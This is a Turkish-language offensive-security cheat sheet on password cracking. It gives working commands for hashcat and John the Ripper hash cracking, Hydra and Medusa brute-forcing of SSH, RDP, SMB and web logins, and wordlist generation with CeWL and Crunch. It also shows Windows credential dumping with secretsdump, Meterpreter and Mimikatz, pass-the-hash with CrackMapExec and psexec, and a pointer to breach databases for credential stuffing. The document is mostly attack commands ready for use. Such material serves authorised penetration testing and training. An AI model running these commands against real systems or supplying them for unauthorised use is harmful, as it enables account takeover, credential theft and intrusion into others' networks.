# 🔑 Parola Kırma

> Hash kırma, online brute-force, wordlist hazırlama, kimlik doğrulama saldırıları ve kimlik bilgisi doldurma teknikleri.

---

## 📖 Parola Saldırısı Türleri

```text
Brute-Force    : Tüm kombinasyonları dene (yavaş)
Dictionary     : Wordlist kullan (hızlı, etkili)
Kural Tabanlı  : Wordlist + dönüşüm kuralları
Rainbow Table  : Önceden hesaplanmış hash tablosu
Credential Stuffing : Sızdırılmış liste ile login
Pass-the-Hash  : Hash doğrudan kimlik doğrulamada
```

---

## 🌊 Hashcat — GPU Hızlandırmalı

```bash
# Hash türlerini listele
hashcat --help | grep -i ntlm
hashcat --example-hashes | grep -A2 "NTLM"

# Yaygın hash türleri (-m numaraları)
# -m 0     → MD5
# -m 100   → SHA1
# -m 1400  → SHA256
# -m 1800  → sha512crypt (Linux $6$)
# -m 500   → md5crypt (Linux $1$)
# -m 3200  → bcrypt ($2*)
# -m 1000  → NTLM (Windows)
# -m 5600  → NetNTLMv2 (Responder ile yakalanan)
# -m 13100 → Kerberos TGS-REP (AS-REP Roasting)
# -m 22100 → BitLocker
# -m 13600 → WinZip

# Dictionary saldırısı (-a 0)
hashcat -m 1000 ntlm_hash.txt rockyou.txt
hashcat -m 0 md5_hash.txt /usr/share/wordlists/rockyou.txt

# Kural tabanlı saldırı (en etkili)
hashcat -m 1000 hash.txt rockyou.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -m 1000 hash.txt rockyou.txt -r rules/OneRuleToRuleThemAll.rule

# Brute-force (mask attack, -a 3)
hashcat -m 1000 hash.txt -a 3 ?a?a?a?a?a?a?a?a   # 8 karakter tüm
hashcat -m 1000 hash.txt -a 3 ?u?l?l?l?d?d?d?d   # Büyük+küçük+4rakam
hashcat -m 1000 hash.txt -a 3 Pass?d?d?d?d        # Pass1234 formatı

# Kombinasyon (-a 1)
hashcat -m 1000 hash.txt -a 1 wordlist1.txt wordlist2.txt

# Hash türü otomatik tanıma
hashcat hash.txt --identify

# Kırılan parolaları göster
hashcat -m 1000 hash.txt rockyou.txt --show

# Mask sembolleri:
# ?l = küçük harf (a-z)
# ?u = büyük harf (A-Z)
# ?d = rakam (0-9)
# ?s = özel karakter
# ?a = tümü (?l?u?d?s)
```

---

## 🔨 John the Ripper — CPU Tabanlı

```bash
# Otomatik format tespiti
john hash.txt

# Format belirt
john --format=NT hash.txt
john --format=md5crypt hash.txt
john --format=bcrypt hash.txt

# Wordlist kullan
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

# Kural uygula
john --wordlist=rockyou.txt --rules=best64 hash.txt
john --wordlist=rockyou.txt --rules=KoreLogic hash.txt

# Kırılan parolaları göster
john --show hash.txt

# Format dönüştürücüler
zip2john dosya.zip > zip_hash.txt
rar2john dosya.rar > rar_hash.txt
pdf2john dosya.pdf > pdf_hash.txt
office2john dosya.docx > office_hash.txt
ssh2john id_rsa > ssh_hash.txt     # Şifreli SSH private key
keepass2john database.kdbx > keepass_hash.txt
```

---

## 🌐 Online Brute-Force — Hydra

```bash
# SSH brute-force
hydra -l root -P rockyou.txt ssh://192.168.1.10
hydra -L users.txt -P rockyou.txt ssh://192.168.1.10
hydra -l admin -P rockyou.txt -t 4 ssh://192.168.1.10  # 4 thread

# FTP
hydra -l admin -P rockyou.txt ftp://192.168.1.10

# HTTP POST login
hydra -l admin -P rockyou.txt 192.168.1.10 http-post-form \
  "/login.php:username=^USER^&password=^PASS^:Invalid credentials"

# HTTP GET login
hydra -l admin -P rockyou.txt http-get://192.168.1.10/admin/

# RDP
hydra -l administrator -P rockyou.txt rdp://192.168.1.10

# SMB
hydra -l administrator -P rockyou.txt smb://192.168.1.10

# MySQL
hydra -l root -P rockyou.txt mysql://192.168.1.10

# VNC
hydra -P rockyou.txt vnc://192.168.1.10

# Birden fazla hedef
hydra -l admin -P rockyou.txt -M hedefler.txt ssh
```

---

## 🛡️ Medusa

```bash
# SSH
medusa -h 192.168.1.10 -u admin -P rockyou.txt -M ssh

# FTP
medusa -h 192.168.1.10 -u admin -P rockyou.txt -M ftp

# HTTP
medusa -h 192.168.1.10 -u admin -P rockyou.txt -M http -m DIR:/admin

# Hız ayarı
medusa -h 192.168.1.10 -u admin -P rockyou.txt -M ssh -t 5  # 5 thread
```

---

## 🏗️ Wordlist Hazırlama

### CeWL — Web Sitesinden Wordlist

```bash
# Hedef web sitesinden kelimeler çek
cewl http://hedef.com -m 5 -w hedef_wordlist.txt      # Min 5 karakter
cewl http://hedef.com -m 5 --email -w emailler.txt    # Email adresleri
cewl http://hedef.com -d 3 -m 4 -w derin_wordlist.txt # 3 seviye derin
```

### Crunch — Özel Wordlist Üretimi

```bash
# Crunch kullanımı: crunch min max karakter_seti
crunch 6 8 abcdefghijklmnopqrstuvwxyz0123456789

# Tüm 4 rakamlı PIN'ler
crunch 4 4 0123456789 -o pinler.txt

# Belirli pattern
crunch 8 8 -t Pass@@@@       # Pass0000 → Pass9999
crunch 9 9 -t @@@@@@@@@ -o wordlist.txt  # Tüm 9 karakter

# Büyük dosyaya kaydet
crunch 8 8 abc123 -o büyük_liste.txt
```

### Kurallarla Wordlist Dönüştürme

```bash
# Hashcat kural örnekleri
# l → küçük harf
# u → büyük harf
# c → İlk harf büyük
# r → Ters çevir
# $1 → Sona 1 ekle
# ^! → Başa ! ekle

echo "admin" | hashcat -r /usr/share/hashcat/rules/best64.rule --stdout
# admin1, Admin, admin!, 1admin, admin123 vb. üretir
```

---

## 🪟 Windows Hash'leri Çıkarma

```bash
# Secretsdump (Impacket) — uzak veya lokal
python3 impacket/secretsdump.py administrator:P@ss123@192.168.1.10
python3 impacket/secretsdump.py -sam SAM -system SYSTEM -security SECURITY LOCAL

# Meterpreter'dan
meterpreter> hashdump
meterpreter> load kiwi
meterpreter> creds_all

# Mimikatz
mimikatz# sekurlsa::logonpasswords
mimikatz# lsadump::sam
mimikatz# lsadump::dcsync /domain:hedef.local /user:administrator
```

---

## 🔄 Pass-the-Hash (PtH)

```bash
# NTLM hash ile kimlik doğrulama (şifre gerekmez!)
# Format: administrator:500:LM_HASH:NT_HASH:::

# CrackMapExec
crackmapexec smb 192.168.1.0/24 -u administrator -H "NT_HASH_BURAYA"
crackmapexec smb 192.168.1.10 -u administrator -H "aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c"

# Evil-WinRM (PS Remoting)
evil-winrm -i 192.168.1.10 -u administrator -H "NT_HASH"

# Impacket
python3 psexec.py administrator@192.168.1.10 -hashes :NT_HASH
python3 wmiexec.py administrator@192.168.1.10 -hashes :NT_HASH
```

---

## 🔑 Sık Kullanılan Wordlist'ler

```text
/usr/share/wordlists/rockyou.txt          → 14M parola (temel)
/usr/share/seclists/Passwords/            → SecLists koleksiyonu
/usr/share/wordlists/fasttrack.txt        → Hızlı test
/usr/share/metasploit-framework/data/wordlists/
  common_passwords.txt
  common_users.txt
  unix_passwords.txt

SecLists:
  Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt
  Passwords/Leaked-Databases/rockyou-withcount.txt
  Usernames/top-usernames-shortlist.txt
```

---

## 🎯 Özet

```diff
+ hashcat -m 1000 hash.txt rockyou.txt → NTLM hash kır
+ Kural tabanlı saldırı: -r best64.rule (çok etkili)
+ hydra HTTP-POST-form ile web login brute-force
+ CeWL hedef siteden özel wordlist üretir
+ zip2john / ssh2john / office2john → John formatına çevir
+ Pass-the-Hash → Şifreye gerek yok, hash yeterli
+ crackmapexec ile tüm ağda hash ile oturum dene
+ Credential Stuffing için haveibeenpwned ve dehashed kontrol et
```
